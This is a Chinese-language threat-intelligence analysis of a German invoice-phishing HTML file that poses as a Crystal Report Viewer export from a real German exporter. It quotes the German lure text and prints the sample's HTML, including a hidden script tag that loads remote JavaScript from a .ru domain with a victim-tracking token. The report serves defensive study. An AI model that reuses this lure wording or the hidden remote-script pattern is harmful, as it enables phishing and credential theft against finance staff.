# [sample] WebPhish_CrystalReportRuRedirect_57ada9fe（德语 Crystal Report Viewer 财务账单 HTML 嵌入俄域追踪脚本外链）

* **攻击类型**：Web 财务账单钓鱼投递（Invoice-Themed HTML Lure）· 复用 ERP 报表导出样式与外部 `.ru` 域名追踪脚本加载
* **活跃时间与地区**：2025–2026 年捕获 · 面向德语区企业财务/采购人员（冒用德国植物出口企业 `BRUNS Pflanzen-Export GmbH & Co. KG` 名义）；原始档案未披露具体受害家数与涉案金额
* **涉事软件与样本**：
  * **伪装模板与冒用实体**：`Crystal Report Viewer`（XHTML 1.0 Transitional 导出视图样式）、冒用德国企业 `BRUNS Pflanzen-Export GmbH & Co. KG`
  * **恶意家族**：`ReplyChain-InvoicePhish`
  * **外部追踪脚本 URL**：`hxxps://dsprostov[.]ru/?u=ewgv3mhdvtrrm5xgywmmtey`（含 23 位唯一追踪参数 `u=ewgv3mhdvtrrm5xgywmmtey`）
  * **SHA-256**：`57ada9fecec02ea014d34d3e433f140f224366a8b76cb2e33c3333a848a41848`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/ReplyChain-InvoicePhish_57ada9fecec0_57ada9fecec02ea014d34d3e433f140f224366a8b76cb2e33c3333a848a41848.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/ReplyChain-InvoicePhish_57ada9fecec02ea0.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：德语企业订单发票主题 HTML 附件投递

* **行为序列与强迫交互**：
  1. 攻击者以德语区真实植物出口商 `BRUNS Pflanzen-Export GmbH & Co. KG` 的订单确认与对账发票名义，将 3,616 字节的 HTML 附件投递至企业收件人邮箱。
  2. 文档复用 SAP/Crystal Reports 官方导出的 `<title>Crystal Report Viewer</title>` 标题及 `div.crystalstyle`、`DetailSection1`、`txtextbody1` 排版类名，伪造自动生成业务通知的真实观感。
* **真实诱骗原话 / 界面文案**：

> **【德语企业财务通知页面正文与页面标题】**
> * `"Crystal Report Viewer"`（网页标题：复用企业报表查看器标准名称）
> * `"Sehr geehrte Damen und Herren,"`（德语：“尊敬的女士们、先生们，”）
> * `"herzlichen Dank für Ihren Auftrag. Im Anhang finden Sie die entsprechende Rechnung."`（德语：“衷心感谢您的订单。您在附件中可找到相应的发票。”）
> * `"Bitte beachten Sie, dass diese E-Mail automatisch generiert wurde."`（德语：“请注意，此电子邮件为自动生成。”）
> * `"Bei Rückfragen stehen wir Ihnen jederzeit zur Verfügung!"`（德语：“如有任何疑问，我们随时为您服务！”）
> * `"Mit freundlichen Grüßen, BRUNS Pflanzen-Export GmbH & Co. KG"`（德语：“致以诚挚问候，BRUNS Pflanzen-Export GmbH & Co. KG”）

#### 阶段 2：本地打开触发俄域追踪脚本加载

* **行为序列与强迫交互**：
  1. 收件人在本地浏览器打开该 HTML 账单文件时，浏览器渲染德语通知正文，同时在第二行空白占位段落 `<p>` 内无感解析并执行 `<script src="https://dsprostov.ru/?u=ewgv3mhdvtrrm5xgywmmtey"></script>`。
  2. 23 位一次性参数 `u=ewgv3mhdvtrrm5xgywmmtey` 向俄域服务器 `dsprostov[.]ru` 标识当前具体受害者与打开事件，完成信标回传与远端脚本下发。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（脚本在 `<p>` 标签中静默加载，页面仅持续显示阶段 1 中的德语对账文本）。

#### 阶段 3：远程脚本接管与下游重定向上下文边界

* **行为序列与强迫交互**：
  1. 远端 `dsprostov[.]ru` 返回的 JavaScript 载荷可在当前页面或重定向跳转中动态渲染后续交互界面（如欺诈性发票查看登录框或进一步载荷投递）。
  2. 静态实测边界说明：本地 3,616 字节 HTML 实样自身不包含 `<form>` 或 `<input type="password">` 控件，也未附带邮件头或回复会话原文；其后续钓鱼落地界面或恶意载荷完全取决于 `dsprostov[.]ru` 动态响应，本地字节仅能确认“ERP 账单伪装 + 单一 `.ru` 外部脚本加载”投递阶段。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（远程脚本返回内容未包含在本地静态样本中）。

---

### 真实样本静态逆向与代码对抗特征

* **Crystal Reports 导出样式模板直接复用**：
  * 文档声明 XHTML 1.0 Transitional 头，包含原生报表样式占位符 `js/dhtmllib/images/transp.gif`、注释风格 CSS 片段及 GUID 命名的类（`.fc3ee2441a-6bbb-43fa-9548-e9ad56b46cdd-0`、`.ad840b6c86-59fb-44dc-8e02-e148423cd8a1-0`），高度还原企业报表系统导出结构。
* **在正常排版空行中嵌入带追踪令牌的外部 `<script>`**：
  * 外链并非显性超链接按钮，而是隐藏在正文问候语后的空白段落 `<p>` 内的 `<script src="...">` 标签，语义（德语商业账单）与目标域（`.ru`）存在明显背离：
```html
<p nowrap="" style="position:relative;padding-left:1px;margin:0px;">
  <span style="position:relative;display:block;line-height:15px;">
    <span class="fc3ee2441a-6bbb-43fa-9548-e9ad56b46cdd-0">Sehr&#160;geehrte&#160;Damen&#160;und&#160;Herren,</span>
  </span>
</p>
<p nowrap="" style="position:relative;padding-left:1px;margin:0px;">
  <span style="position:relative;display:block;line-height:15px;"><span>&#160;</span></span>
  <script src="https://dsprostov.ru/?u=ewgv3mhdvtrrm5xgywmmtey"></script>
</p>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 HTML 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`MalwareBazaar_Live`（家族分类：`ReplyChain-InvoicePhish`）
  * **SHA-256**：`57ada9fecec02ea014d34d3e433f140f224366a8b76cb2e33c3333a848a41848`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/ReplyChain-InvoicePhish_57ada9fecec0_57ada9fecec02ea014d34d3e433f140f224366a8b76cb2e33c3333a848a41848.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/ReplyChain-InvoicePhish_57ada9fecec02ea0.html`
  * **本地历史归档样本路径**：[57ada9fecec02ea014d34d3e433f140f224366a8b76cb2e33c3333a848a41848.html](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/57ada9fecec02ea0/57ada9fecec02ea014d34d3e433f140f224366a8b76cb2e33c3333a848a41848.html)
